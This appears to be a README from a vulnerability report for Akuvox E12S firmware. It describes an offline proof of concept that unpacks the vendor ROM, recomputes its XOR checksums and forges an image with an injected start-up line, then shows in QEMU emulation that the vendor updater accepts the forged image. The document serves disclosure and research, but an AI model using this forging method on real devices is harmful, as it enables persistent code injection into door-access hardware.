# B03-30 — Akuvox E12S (12.30.2.102) PoC

Offline only: nothing here talks to a device or a network. Tested on the analysis server with
`~/.conda/envs/iotverify/bin` on PATH (`7z`, `unsquashfs`, `mksquashfs`, python 3.11, capstone) and
`/usr/bin/{qemu-mipsel,qemu-system-mipsel,bwrap}`.

## Files

| File | Purpose |
|---|---|
| `romtool.py` | parse a `MORR` image, verify / recompute the two XOR values (`parse`, `restamp`, `patch`) |
| `forge.py` | build `forged.rom` (appfs rebuilt with an injected start-up line) + two tampered controls |
| `emu/dis.py`, `emu/hdrdec.py` | capstone disassembler helper and header decoder (S-box + rotate) used for the report |
| `emu/l2_run.sh`, `emu/fake_mtd` | Level 2: unmodified `/app/bin/upgradetool` under `qemu-mipsel` in a bwrap jail |
| `emu/l1_run.py`, `emu/l1_build.py`, `emu/lab/` | Level 1: full-system QEMU Malta boot of the vendor userland + in-guest updater run |

## Steps

```sh
FW="/path/to/E12 V1.0 Firmware.rar"
work=$(mktemp -d) && cd "$work" && mkdir pkg
7z x -opkg "$FW"                      # pkg/E12 V1.0/12.30.2.102.rom
ROM="$work/pkg/E12 V1.0/12.30.2.102.rom"
unsquashfs -no-progress -d rootfs -offset 2506868 "$ROM"   # squashfs #4 -> /
unsquashfs -no-progress -d app    -offset 4444276 "$ROM"   # squashfs #5 -> /app
P=/path/to/cve_reports/Akuvox/E12S_E12_V1.0_Firmware__B03-30/poc

python3 $P/romtool.py parse "$ROM"                       # both XOR values MATCH on the vendor image
python3 $P/forge.py "$ROM" app out                       # out/{forged,tampered_body,tampered}.rom, out/app_forged
# forged.rom sha256 = c210e0e2c816448571aba7fffa22366fda9ea9c3d2e8aa3adc8d7432c962d6e7 (reproducible)

# Level 2 (about 10 s for a rejected image, 45 s timeout for an accepted one: it loops on "reboot")
ROOTFS=$PWD/rootfs APP=$PWD/app bash $P/emu/l2_run.sh out/forged.rom        l2_forged.log
ROOTFS=$PWD/rootfs APP=$PWD/app bash $P/emu/l2_run.sh out/tampered_body.rom l2_tampered.log

# Level 1 (one VM at a time, ~35 s per run; needs ~/datasets/kernels/vmlinux-4.19.0-21-4kc-malta)
export PY=$HOME/.conda/envs/iotverify/bin/python
ROOTFS=$PWD/rootfs LAB_TAG=forged        $PY $P/emu/l1_run.py l1logs app            test      out/forged.rom
ROOTFS=$PWD/rootfs LAB_TAG=tampered_body $PY $P/emu/l1_run.py l1logs app            test      out/tampered_body.rom
ROOTFS=$PWD/rootfs LAB_TAG=boot_forged   $PY $P/emu/l1_run.py l1logs out/app_forged bootcheck      # boots the forged appfs tree as /app
grep -vE "connect [0-9]+ failed|led_[RB]|rfid_led|test_suspend|reboot ing" l1logs/forged/lab.log
```

## Expected output of the vendor updater (unmodified binary)

| image | output |
|---|---|
| vendor rom, `forged.rom` | `rom_type:0 process_type:0x1 partition_num:0x5 device_id:12 ...` → `check device id:0` → `check sum` → `check process_type` → `partition_id:5 ... partition_size:9416704` (forged) → `open /dev/mtdN fail` (no flash emulated) → `rebooted ..` |
| `tampered_body.rom` | `nRomCheckSum:0x2eb22365 old:0x7e04c8d3`, then `system("reboot -f")` |
| `tampered.rom` | `nCheckSum Fail 84EBFE1 calc:84E4FE1`, then `system("reboot -f")` |

Notes: the Level-1 guest runs the updater in a chroot whose `/proc` holds only a stand-in `mtd` file because the
Debian kernel has no MTD and the updater crashes without `/proc/mtd`. Nothing is written to flash in either level.
